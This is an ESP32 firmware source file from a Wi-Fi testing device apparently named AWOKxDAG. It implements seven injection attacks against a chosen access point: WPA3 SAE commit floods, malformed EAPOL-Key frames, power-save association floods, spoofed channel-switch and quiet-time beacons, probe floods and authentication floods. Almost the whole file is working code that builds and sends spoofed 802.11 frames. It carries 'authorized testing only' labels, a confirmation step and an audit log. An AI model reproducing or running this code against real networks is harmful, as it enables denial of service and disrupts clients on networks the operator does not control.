// AWOKxDAG — Wi-Fi advanced active tests (compiled as part of the sketch)
//
// Authorized RF testing only. Five targeted 802.11 frame injectors against the
// AP selected in the Wi-Fi scan results:
//   0 SAE Commit Flood   — WPA3 authentication commit frames (mbedtls P-256)
//   1 Bad Msg EAPOL      — malformed EAPOL-Key message 1 (WPA2 / WPA3 variant)
//   2 Assoc Sleep        — association requests with the Power Management bit set
//   3 CSA Beacon         — spoofed channel-switch beacons for the target BSSID
//   4 Quiet Beacon       — spoofed Quiet-Time beacons for the target BSSID
//
// Frames are reimplemented from protocol facts in AxD style (no vendor code
// copied); raw TX runs through esp_wifi_80211_tx on the station interface.

const char* const kWifiAttackNames[] = {
    "SAE Commit Flood", "Bad Msg EAPOL", "Assoc Sleep", "CSA Beacon",
    "Quiet Beacon", "Probe Flood", "Auth Flood"};
const char* const kWifiAttackDetails[] = {
    "Flood AP with WPA3 SAE commits", "Send malformed EAPOL key frame",
    "Spoof assoc sleep requests", "Spoof channel-switch beacons",
    "Spoof quiet-time beacons", "Flood target SSID probe requests",
    "Spoof random-MAC auth frames"};
constexpr int kWifiAttackModeCount =
    static_cast<int>(sizeof(kWifiAttackNames) / sizeof(kWifiAttackNames[0]));

int wifiAttackModeCount() { return kWifiAttackModeCount; }
const char* wifiAttackName(int mode) {
  if (mode < 0 || mode >= kWifiAttackModeCount) return "Wi-Fi Test";
  return kWifiAttackNames[mode];
}
const char* wifiAttackDetail(int mode) {
  if (mode < 0 || mode >= kWifiAttackModeCount) return "";
  return kWifiAttackDetails[mode];
}

int wifiAttackMode = 0;
uint8_t wifiAttackBssid[6] = {0};
uint8_t wifiAttackChannel = 0;
String wifiAttackSsid;
uint32_t wifiAttackFramesSent = 0;
uint32_t wifiAttackFailures = 0;
uint32_t wifiAttackStartMs = 0;
uint32_t wifiAttackLastBurstMs = 0;
uint32_t wifiAttackLastDrawMs = 0;
uint32_t wifiAttackSeq = 0;
uint32_t wifiAttackReplay = 0;

mbedtls_ecp_group wifiAttackSaeGroup;
mbedtls_ecp_point wifiAttackSaePoint;
mbedtls_mpi wifiAttackSaeScalar;
mbedtls_ctr_drbg_context wifiAttackSaeDrbg;
bool wifiAttackSaeInited = false;
bool wifiAttackSaeReady = false;

int wifiAttackEntropy(void*, unsigned char* out, size_t len) {
  esp_fill_random(out, len);
  return 0;
}

void wifiAttackSaeFree() {
  if (!wifiAttackSaeInited) return;
  mbedtls_ecp_group_free(&wifiAttackSaeGroup);
  mbedtls_ecp_point_free(&wifiAttackSaePoint);
  mbedtls_mpi_free(&wifiAttackSaeScalar);
  mbedtls_ctr_drbg_free(&wifiAttackSaeDrbg);
  wifiAttackSaeInited = false;
  wifiAttackSaeReady = false;
}

bool wifiAttackSaeInit() {
  if (wifiAttackSaeReady) return true;
  mbedtls_ecp_group_init(&wifiAttackSaeGroup);
  mbedtls_ecp_point_init(&wifiAttackSaePoint);
  mbedtls_mpi_init(&wifiAttackSaeScalar);
  mbedtls_ctr_drbg_init(&wifiAttackSaeDrbg);
  wifiAttackSaeInited = true;
  static const unsigned char kPers[] = "awokxdag-sae";
  if (mbedtls_ctr_drbg_seed(&wifiAttackSaeDrbg, wifiAttackEntropy, nullptr, kPers,
                            sizeof(kPers) - 1) != 0) {
    wifiAttackSaeFree();
    return false;
  }
  if (mbedtls_ecp_group_load(&wifiAttackSaeGroup, MBEDTLS_ECP_DP_SECP256R1) != 0) {
    wifiAttackSaeFree();
    return false;
  }
  wifiAttackSaeReady = true;
  return true;
}

bool wifiAttackTargetValid(uint8_t* bssidOut, uint8_t* channelOut) {
  uint8_t bssid[6];
  if (!parseBssid(selectedWifi.bssid, bssid)) return false;
  if (selectedWifi.channel <= 0 || selectedWifi.channel > 196) return false;
  if (bssidOut) memcpy(bssidOut, bssid, 6);
  if (channelOut) *channelOut = static_cast<uint8_t>(selectedWifi.channel);
  return true;
}

bool wifiAttackHasTarget() { return wifiAttackTargetValid(nullptr, nullptr); }

void wifiAttackRandomLocalMac(uint8_t* mac) {
  esp_fill_random(mac, 6);
  mac[0] = static_cast<uint8_t>((mac[0] & 0xFE) | 0x02);  // unicast, local
}

void wifiAttackWriteSeq(uint8_t* frame) {
  const uint16_t seq = static_cast<uint16_t>((wifiAttackSeq++ & 0x0FFF) << 4);
  frame[22] = static_cast<uint8_t>(seq & 0xFF);
  frame[23] = static_cast<uint8_t>(seq >> 8);
}

bool wifiAttackIsWpa3(wifi_auth_mode_t auth) {
  switch (auth) {
    case WIFI_AUTH_WPA3_PSK:
    case WIFI_AUTH_WPA2_WPA3_PSK:
    case WIFI_AUTH_WPA3_EXT_PSK:
    case WIFI_AUTH_WPA3_EXT_PSK_MIXED_MODE:
    case WIFI_AUTH_WPA3_ENT_192:
    case WIFI_AUTH_WPA3_ENTERPRISE:
    case WIFI_AUTH_WPA2_WPA3_ENTERPRISE:
      return true;
    default:
      return false;
  }
}

uint8_t wifiAttackPickAlternateChannel(uint8_t current) {
  if (current <= 14) {
    for (int attempt = 0; attempt < 16; ++attempt) {
      const uint8_t ch = static_cast<uint8_t>(1 + (esp_random() % 13));
      if (ch != current) return ch;
    }
    return current == 1 ? 6 : 1;
  }
  static const uint8_t k5Ghz[] = {36, 40, 44, 48, 52, 56, 60, 64, 100, 104,
                                  108, 112, 116, 120, 124, 128, 132, 136, 140,
                                  144, 149, 153, 157, 161, 165};
  constexpr int kCount = static_cast<int>(sizeof(k5Ghz) / sizeof(k5Ghz[0]));
  for (int attempt = 0; attempt < 16; ++attempt) {
    const uint8_t ch = k5Ghz[esp_random() % kCount];
    if (ch != current) return ch;
  }
  return current == 36 ? 40 : 36;
}

// 802.11 Authentication frame carrying a WPA3 SAE Commit (P-256).
size_t buildWifiSaeCommitFrame(uint8_t* frame, size_t cap, const uint8_t* bssid) {
  constexpr size_t kFrameLen = 128;
  if (cap < kFrameLen || !wifiAttackSaeReady) return 0;

  bool scalarOk = false;
  for (int attempt = 0; attempt < 16; ++attempt) {
    if (mbedtls_mpi_fill_random(&wifiAttackSaeScalar, 32,
                                mbedtls_ctr_drbg_random,
                                &wifiAttackSaeDrbg) != 0)
      continue;
    if (mbedtls_mpi_cmp_int(&wifiAttackSaeScalar, 1) < 0) continue;
    if (mbedtls_mpi_cmp_mpi(&wifiAttackSaeScalar, &wifiAttackSaeGroup.N) >= 0)
      continue;
    scalarOk = true;
    break;
  }
  if (!scalarOk) return 0;
  if (mbedtls_ecp_mul(&wifiAttackSaeGroup, &wifiAttackSaePoint,
                      &wifiAttackSaeScalar, &wifiAttackSaeGroup.G,
                      mbedtls_ctr_drbg_random, &wifiAttackSaeDrbg) != 0)
    return 0;
  uint8_t pointBin[65];
  size_t pointLen = 0;
  if (mbedtls_ecp_point_write_binary(&wifiAttackSaeGroup, &wifiAttackSaePoint,
                                     MBEDTLS_ECP_PF_UNCOMPRESSED, &pointLen,
                                     pointBin, sizeof(pointBin)) != 0 ||
      pointLen != 65)
    return 0;

  memset(frame, 0, kFrameLen);
  frame[0] = 0xB0;
  frame[1] = 0x00;
  memcpy(frame + 4, bssid, 6);   // addr1 destination = AP BSSID
  wifiAttackRandomLocalMac(frame + 10);  // addr2 spoofed station
  memcpy(frame + 16, bssid, 6);  // addr3 BSSID
  wifiAttackWriteSeq(frame);
  // SAE group: P-256 (19), algorithm 3 (SAE), transaction seq 1 (commit).
  frame[24] = 0x03;
  frame[25] = 0x00;
  frame[26] = 0x01;
  frame[27] = 0x00;
  frame[28] = 0x00;
  frame[29] = 0x00;
  frame[30] = 0x13;
  frame[31] = 0x00;
  if (mbedtls_mpi_write_binary(&wifiAttackSaeScalar, frame + 32, 32) != 0)
    return 0;
  memcpy(frame + 64, pointBin + 1, 64);  // x || y (uncompressed minus 0x04)
  return kFrameLen;
}

// Malformed EAPOL-Key message 1: WPA2 template 153 B, WPA3 variant 131 B (the
// key data is cut off while the key data length still says 22).
size_t buildWifiEapolBadMsgFrame(uint8_t* frame, size_t cap, const uint8_t* bssid,
                                 bool wpa3, uint32_t replay) {
  const size_t len = wpa3 ? 131 : 153;
  if (cap < len) return 0;
  memset(frame, 0, len);
  frame[0] = 0x08;
  frame[1] = 0x02;  // data frame, FromDS
  memset(frame + 4, 0xFF, 6);  // addr1 broadcast
  memcpy(frame + 10, bssid, 6);  // addr2 source = BSSID
  memcpy(frame + 16, bssid, 6);  // addr3 BSSID
  frame[22] = 0x30;
  frame[23] = 0x00;
  // LLC/SNAP + EtherType 0x888E (EAPOL)
  frame[24] = 0xAA;
  frame[25] = 0xAA;
  frame[26] = 0x03;
  frame[27] = 0x00;
  frame[28] = 0x00;
  frame[29] = 0x00;
  frame[30] = 0x88;
  frame[31] = 0x8E;
  frame[32] = 0x02;  // 802.1X version
  frame[33] = 0x03;  // EAPOL-Key
  frame[34] = 0x00;
  frame[35] = wpa3 ? 0x5F : 0x75;  // EAPOL length big-endian
  frame[36] = 0x02;  // key descriptor type: RSN
  frame[37] = 0x00;
  frame[38] = wpa3 ? 0xCB : 0xCA;  // key info (malformed bits)
  frame[39] = 0x00;
  frame[40] = wpa3 ? 0x00 : 0x10;  // key length
  for (int i = 0; i < 8; ++i)
    frame[41 + i] = static_cast<uint8_t>((replay >> (i * 8)) & 0xFF);
  esp_fill_random(frame + 49, 32);  // nonce
  frame[129] = 0x00;
  frame[130] = 0x16;  // key data length = 22
  if (!wpa3) {
    static const uint8_t kKeyDataPrefix[] = {0xDD, 0x14, 0x00,
                                             0x0F, 0xAC, 0x04};
    memcpy(frame + 131, kKeyDataPrefix, sizeof(kKeyDataPrefix));
    esp_fill_random(frame + 137, 16);  // PMKID
  }
  return len;
}

// Association Request with the Power Management bit set and a fresh station
// MAC per frame, aimed at filling the target AP's association table with
// sleeping stations.
size_t buildWifiAssocSleepFrame(uint8_t* frame, size_t cap, const uint8_t* bssid,
                                const String& ssid) {
  uint8_t ie[160];
  size_t ieLen = 0;
  const size_t ssidLen = min(static_cast<size_t>(ssid.length()), size_t(32));
  ie[ieLen++] = 0x00;
  ie[ieLen++] = static_cast<uint8_t>(ssidLen);
  if (ssidLen) {
    memcpy(ie + ieLen, ssid.c_str(), ssidLen);
    ieLen += ssidLen;
  }
  static const uint8_t kRates[] = {0x01, 0x04, 0x82, 0x04, 0x0B, 0x16};
  memcpy(ie + ieLen, kRates, sizeof(kRates));
  ieLen += sizeof(kRates);
  static const uint8_t kPowerCap[] = {0x21, 0x02, 0x01, 0x15};
  memcpy(ie + ieLen, kPowerCap, sizeof(kPowerCap));
  ieLen += sizeof(kPowerCap);
  static const uint8_t kChannels[] = {0x24, 0x02, 0x01, 0x0D};
  memcpy(ie + ieLen, kChannels, sizeof(kChannels));
  ieLen += sizeof(kChannels);
  static const uint8_t kRsn[] = {
      0x30, 0x14, 0x01, 0x00, 0x00, 0x0F, 0xAC, 0x04, 0x01, 0x00, 0x00,
      0x0F, 0xAC, 0x04, 0x01, 0x00, 0x00, 0x0F, 0xAC, 0x02, 0x0C, 0x00};
  memcpy(ie + ieLen, kRsn, sizeof(kRsn));
  ieLen += sizeof(kRsn);
  static const uint8_t kOpClasses[] = {
      0x3B, 0x14, 0x51, 0x86, 0x85, 0x84, 0x83, 0x81, 0x7F, 0x7E, 0x7D, 0x7C,
      0x7B, 0x7A, 0x79, 0x78, 0x77, 0x76, 0x75, 0x74, 0x73, 0x51};
  memcpy(ie + ieLen, kOpClasses, sizeof(kOpClasses));
  ieLen += sizeof(kOpClasses);
  static const uint8_t kVendor[] = {0xDD, 0x0A, 0x00, 0x10, 0x18, 0x02,
                                    0x00, 0x00, 0x10, 0x00, 0x00, 0x02};
  memcpy(ie + ieLen, kVendor, sizeof(kVendor));
  ieLen += sizeof(kVendor);

  const size_t total = 30 + ieLen;
  if (cap < total) return 0;
  uint8_t header[30] = {0};
  header[0] = 0x00;
  header[1] = 0x10;  // PwrMgmt bit set
  header[2] = 0x3A;
  header[3] = 0x01;
  memcpy(header + 4, bssid, 6);  // addr1 destination = AP BSSID
  wifiAttackRandomLocalMac(header + 10);  // addr2 spoofed station
  memcpy(header + 16, bssid, 6);  // addr3 BSSID
  const uint16_t seq = static_cast<uint16_t>((wifiAttackSeq++ & 0x0FFF) << 4);
  header[22] = static_cast<uint8_t>(seq & 0xFF);
  header[23] = static_cast<uint8_t>(seq >> 8);
  header[24] = 0x31;  // capability: ESS | Privacy | ShortPreamble
  header[25] = 0x00;
  header[26] = 0x0A;  // listen interval 10
  header[27] = 0x00;
  header[28] = 0x00;  // SSID tag
  header[29] = static_cast<uint8_t>(ssidLen);
  memcpy(frame, header, sizeof(header));
  memcpy(frame + sizeof(header), ie, ieLen);
  return total;
}

size_t wifiAttackAppendBeaconHeader(uint8_t* frame, size_t cap,
                                    const uint8_t* bssid, const String& ssid,
                                    uint8_t channel) {
  const size_t ssidLen = min(static_cast<size_t>(ssid.length()), size_t(32));
  const size_t baseLen = 36 + 2 + ssidLen;
  if (cap < baseLen) return 0;
  memset(frame, 0, 36);
  frame[0] = 0x80;
  frame[1] = 0x00;
  memset(frame + 4, 0xFF, 6);  // addr1 broadcast
  memcpy(frame + 10, bssid, 6);  // addr2
  memcpy(frame + 16, bssid, 6);  // addr3
  wifiAttackWriteSeq(frame);
  const uint32_t ts = millis() * 1000UL;
  for (int i = 0; i < 4; ++i)
    frame[24 + i] = static_cast<uint8_t>((ts >> (i * 8)) & 0xFF);
  frame[32] = 0x64;  // beacon interval 100 TU
  frame[33] = 0x00;
  frame[34] = 0x31;  // capability: ESS | Privacy | ShortPreamble
  frame[35] = 0x00;
  size_t len = 36;
  frame[len++] = 0x00;
  frame[len++] = static_cast<uint8_t>(ssidLen);
  if (ssidLen) {
    memcpy(frame + len, ssid.c_str(), ssidLen);
    len += ssidLen;
  }
  // Supported rates
  static const uint8_t kRates[] = {0x01, 0x08, 0x82, 0x84, 0x8B,
                                   0x96, 0x24, 0x30, 0x48, 0x6C};
  memcpy(frame + len, kRates, sizeof(kRates));
  len += sizeof(kRates);
  // DS parameter set
  frame[len++] = 0x03;
  frame[len++] = 0x01;
  frame[len++] = channel;
  return len;
}

// Spoofed beacon carrying a Channel Switch Announcement (tag 37) telling
// clients to move to a different channel in the same band.
size_t buildWifiCsaBeaconFrame(uint8_t* frame, size_t cap, const uint8_t* bssid,
                               const String& ssid, uint8_t channel) {
  size_t len = wifiAttackAppendBeaconHeader(frame, cap, bssid, ssid, channel);
  if (!len || cap < len + 5) return 0;
  const uint8_t newChannel = wifiAttackPickAlternateChannel(channel);
  frame[len++] = 0x25;  // Channel Switch Announcement
  frame[len++] = 0x03;
  frame[len++] = 0x01;  // mode
  frame[len++] = newChannel;
  frame[len++] = 0xFF;  // switch count
  return len;
}

// Spoofed beacon carrying a Quiet IE (tag 40) plus the country / power /
// TIM / extended-rates context Marauder-class quiet beacons include.
size_t buildWifiQuietBeaconFrame(uint8_t* frame, size_t cap, const uint8_t* bssid,
                                 const String& ssid, uint8_t channel) {
  size_t len = wifiAttackAppendBeaconHeader(frame, cap, bssid, ssid, channel);
  if (!len || cap < len + 34) return 0;
  static const uint8_t kCountry[] = {0x07, 0x06, 0x55, 0x53,
                                     0x20, 0x64, 0x0B, 0x14};
  memcpy(frame + len, kCountry, sizeof(kCountry));
  len += sizeof(kCountry);
  static const uint8_t kPower[] = {0x20, 0x01, 0x00};
  memcpy(frame + len, kPower, sizeof(kPower));
  len += sizeof(kPower);
  static const uint8_t kTim[] = {0x05, 0x04, 0x00, 0x01, 0x00, 0x00};
  memcpy(frame + len, kTim, sizeof(kTim));
  len += sizeof(kTim);
  static const uint8_t kExtRates[] = {0x32, 0x04, 0x0C, 0x12, 0x18, 0x60};
  memcpy(frame + len, kExtRates, sizeof(kExtRates));
  len += sizeof(kExtRates);
  static const uint8_t kQuiet[] = {0x28, 0x06, 0x01, 0x05,
                                   0xFF, 0xFF, 0x00, 0x64};
  memcpy(frame + len, kQuiet, sizeof(kQuiet));
  len += sizeof(kQuiet);
  return len;
}

// 802.11 Probe Request flood for the target SSID, from a fresh random local
// station MAC each frame (Marauder's Probe Flood / probe-request attack).
size_t buildWifiProbeFloodFrame(uint8_t* frame, size_t cap, const String& ssid) {
  const size_t ssidLen = min(static_cast<size_t>(ssid.length()), size_t(32));
  static const uint8_t kRates[] = {0x01, 0x08, 0x82, 0x84, 0x8B,
                                   0x96, 0x24, 0x30, 0x48, 0x6C};
  const size_t total = 24 + 2 + ssidLen + sizeof(kRates);
  if (cap < total) return 0;
  memset(frame, 0, total);
  frame[0] = 0x40;  // Probe Request, management
  frame[1] = 0x00;
  memset(frame + 4, 0xFF, 6);  // addr1 broadcast
  wifiAttackRandomLocalMac(frame + 10);  // addr2 spoofed station
  memset(frame + 16, 0xFF, 6);  // addr3 broadcast
  wifiAttackWriteSeq(frame);
  size_t len = 24;
  frame[len++] = 0x00;  // SSID
  frame[len++] = static_cast<uint8_t>(ssidLen);
  if (ssidLen) {
    memcpy(frame + len, ssid.c_str(), ssidLen);
    len += ssidLen;
  }
  memcpy(frame + len, kRates, sizeof(kRates));
  len += sizeof(kRates);
  return len;
}

// Open-system 802.11 Authentication request from a fresh random local station
// MAC (HaleHound's active Auth Flood: exhausts the AP's client/state table).
size_t buildWifiAuthFloodFrame(uint8_t* frame, size_t cap, const uint8_t* bssid) {
  constexpr size_t kLen = 30;
  if (cap < kLen) return 0;
  memset(frame, 0, kLen);
  frame[0] = 0xB0;  // Authentication, management
  frame[1] = 0x00;
  memcpy(frame + 4, bssid, 6);   // addr1 destination = AP
  wifiAttackRandomLocalMac(frame + 10);  // addr2 spoofed station
  memcpy(frame + 16, bssid, 6);  // addr3 BSSID
  wifiAttackWriteSeq(frame);
  // Auth algorithm 0 (open system), transaction seq 1, status 0.
  frame[26] = 0x01;
  return kLen;
}

void sendWifiAttackBurst() {
  if (!wifiAttackActive) return;
  esp_wifi_set_channel(wifiAttackChannel, WIFI_SECOND_CHAN_NONE);
  uint8_t frame[192];
  const bool wpa3 = wifiAttackIsWpa3(selectedWifi.auth);
  const int copies = (wifiAttackMode == 0) ? 1 : kWifiAttackFramesPerBurst;
  for (int i = 0; i < copies; ++i) {
    size_t len = 0;
    switch (wifiAttackMode) {
      case 0:
        len = buildWifiSaeCommitFrame(frame, sizeof(frame), wifiAttackBssid);
        break;
      case 1:
        len = buildWifiEapolBadMsgFrame(frame, sizeof(frame), wifiAttackBssid,
                                        wpa3, ++wifiAttackReplay);
        break;
      case 2:
        len = buildWifiAssocSleepFrame(frame, sizeof(frame), wifiAttackBssid,
                                       wifiAttackSsid);
        break;
      case 3:
        len = buildWifiCsaBeaconFrame(frame, sizeof(frame), wifiAttackBssid,
                                      wifiAttackSsid, wifiAttackChannel);
        break;
      case 4:
        len = buildWifiQuietBeaconFrame(frame, sizeof(frame), wifiAttackBssid,
                                        wifiAttackSsid, wifiAttackChannel);
        break;
      case 5:
        len = buildWifiProbeFloodFrame(frame, sizeof(frame), wifiAttackSsid);
        break;
      case 6:
        len = buildWifiAuthFloodFrame(frame, sizeof(frame), wifiAttackBssid);
        break;
      default:
        break;
    }
    if (!len) {
      ++wifiAttackFailures;
      continue;
    }
    if (esp_wifi_80211_tx(WIFI_IF_STA, frame, static_cast<int>(len), false) ==
        ESP_OK) {
      ++wifiAttackFramesSent;
    } else {
      ++wifiAttackFailures;
    }
  }
}

String wifiAttackAuditDetails() {
  const int mode = (wifiAttackMode >= 0 && wifiAttackMode < kWifiAttackModeCount)
                       ? wifiAttackMode
                       : 0;
  return String("mode=") + kWifiAttackNames[mode] + "; bssid=" +
         macToString(wifiAttackBssid) + "; ch=" + String(wifiAttackChannel);
}

void drawWifiAttack() {
  currentView = View::kWifiAttack;
  display.fillScreen(kBackground);
  const int mode = (wifiAttackMode >= 0 && wifiAttackMode < kWifiAttackModeCount)
                       ? wifiAttackMode
                       : 0;
  if (!wifiAttackTargetValid(nullptr, nullptr)) {
    drawHeader("WIFI ATTACK", kWifiAttackNames[mode]);
    display.setTextSize(1);
    display.setTextColor(kWarn, kBackground);
    display.setCursor(scaleX(8), scaleY(64));
    display.print("No target AP selected.");
    display.setTextColor(kMuted, kBackground);
    display.setCursor(scaleX(8), scaleY(90));
    display.print("Recon > Wi-Fi Scan, tap a network,");
    display.setCursor(scaleX(8), scaleY(104));
    display.print("then relaunch this test.");
    display.setCursor(scaleX(8), scaleY(132));
    display.print("Target stays on the selected AP.");
    drawFooter("Back", "Home");
    return;
  }

  drawHeader("WIFI ATTACK", String(kWifiAttackNames[mode]) + " | authorized use");
  display.setTextSize(2);
  display.setTextColor(wifiAttackActive ? kBad : kMuted, kBackground);
  display.setCursor(scaleX(6), scaleY(52));
  display.print(wifiAttackActive ? "TRANSMITTING" : "IDLE");

  display.setTextSize(1);
  display.setTextColor(ILI9341_WHITE, kBackground);
  display.setCursor(scaleX(6), scaleY(92));
  display.print("Target: ");
  display.print(clipped(selectedWifi.ssid.length() ? selectedWifi.ssid
                                                   : selectedWifi.bssid,
                        28));
  display.setCursor(scaleX(6), scaleY(106));
  display.printf("BSSID: %s", selectedWifi.bssid.c_str());
  display.setCursor(scaleX(6), scaleY(120));
  display.printf("Ch %ld (%sG)  %s", static_cast<long>(selectedWifi.channel),
                 bandLabel(selectedWifi.channel),
                 authLongLabel(selectedWifi.auth));
  display.setCursor(scaleX(6), scaleY(138));
  display.printf("Frames sent: %lu",
                 static_cast<unsigned long>(wifiAttackFramesSent));
  display.setCursor(scaleX(6), scaleY(152));
  display.printf("Failures:    %lu",
                 static_cast<unsigned long>(wifiAttackFailures));
  const uint32_t elapsed =
      wifiAttackActive ? (millis() - wifiAttackStartMs) / 1000 : 0;
  display.setCursor(scaleX(6), scaleY(166));
  display.printf("Elapsed: %lus", static_cast<unsigned long>(elapsed));

  display.drawFastHLine(scaleX(6), scaleY(182), scaleX(228), kPanel);
  display.setTextColor(kBad, kBackground);
  display.setCursor(scaleX(6), scaleY(190));
  display.print("Authorized testing only.");
  display.setTextColor(kMuted, kBackground);
  display.setCursor(scaleX(6), scaleY(206));
  display.print("Spoofed 802.11 frames target only");
  display.setCursor(scaleX(6), scaleY(218));
  display.print("the AP selected in Wi-Fi Scan.");
  display.setCursor(scaleX(6), scaleY(230));
  display.print("May disrupt nearby clients.");
  drawConfirmBanner();
  drawFooter("Back", wifiAttackActive ? "Stop" : "Start");
}

void startWifiAttackMode(int mode) {
  if (mode < 0 || mode >= kWifiAttackModeCount) return;
  wifiAttackMode = mode;
  uint8_t bssid[6];
  uint8_t channel = 0;
  if (!wifiAttackTargetValid(bssid, &channel)) {
    wifiAttackActive = false;
    Serial.println("[wifitest] no target AP selected");
    drawWifiAttack();
    return;
  }
  if (!confirmActiveTest(kWifiAttackNames[mode])) {
    wifiAttackActive = false;
    drawWifiAttack();
    return;
  }
  if (!stopActiveTools()) return;
  releaseBleMemory();
  if (!ensureWifiStation(false)) {
    wifiAttackActive = false;
    drawWifiAttack();
    return;
  }
  WiFi.disconnect(true, false);
  WiFi.mode(WIFI_MODE_STA);
  esp_wifi_set_ps(WIFI_PS_NONE);

  if (mode == 0 && !wifiAttackSaeInit()) {
    wifiAttackActive = false;
    recordFirmwareAudit("active_test", "wifi_adv_start", "failed",
                        "mode=SAE Commit Flood; crypto init failed");
    Serial.println("[wifitest] SAE crypto init failed");
    drawWifiAttack();
    return;
  }

  memcpy(wifiAttackBssid, bssid, 6);
  wifiAttackChannel = channel;
  wifiAttackSsid = selectedWifi.ssid;
  wifiAttackFramesSent = 0;
  wifiAttackFailures = 0;
  wifiAttackSeq = 0;
  wifiAttackReplay = 0;
  wifiAttackStartMs = millis();
  wifiAttackLastBurstMs = 0;
  wifiAttackLastDrawMs = millis();
  signalMonitorActive = false;
  wifiAttackActive = true;
  recordFirmwareAudit("active_test", "wifi_adv_start", "success",
                      wifiAttackAuditDetails());
  Serial.printf("[wifitest] started mode=%s bssid=%s ch=%u\n",
                kWifiAttackNames[mode], macToString(wifiAttackBssid).c_str(),
                static_cast<unsigned>(wifiAttackChannel));
  drawWifiAttack();
  sendWifiAttackBurst();
  wifiAttackLastBurstMs = millis();
}

void stopWifiAttack() {
  if (!wifiAttackActive) return;
  wifiAttackActive = false;
  wifiAttackSaeFree();
  WiFi.mode(WIFI_MODE_STA);
  WiFi.disconnect(true, false);
  recordFirmwareAudit("active_test", "wifi_adv_stop", "success",
                      wifiAttackAuditDetails() +
                          "; frames=" + String(wifiAttackFramesSent));
  Serial.printf("[wifitest] stopped; %lu frame(s), %lu failure(s)\n",
                static_cast<unsigned long>(wifiAttackFramesSent),
                static_cast<unsigned long>(wifiAttackFailures));
}

void updateWifiAttack() {
  if (!wifiAttackActive || currentView != View::kWifiAttack) return;
  const uint32_t now = millis();
  if (now - wifiAttackLastBurstMs >= kWifiAttackBurstMs) {
    wifiAttackLastBurstMs = now;
    sendWifiAttackBurst();
  }
  if (now - wifiAttackLastDrawMs >= kWifiAttackRedrawMs) {
    wifiAttackLastDrawMs = now;
    drawWifiAttack();
  }
}
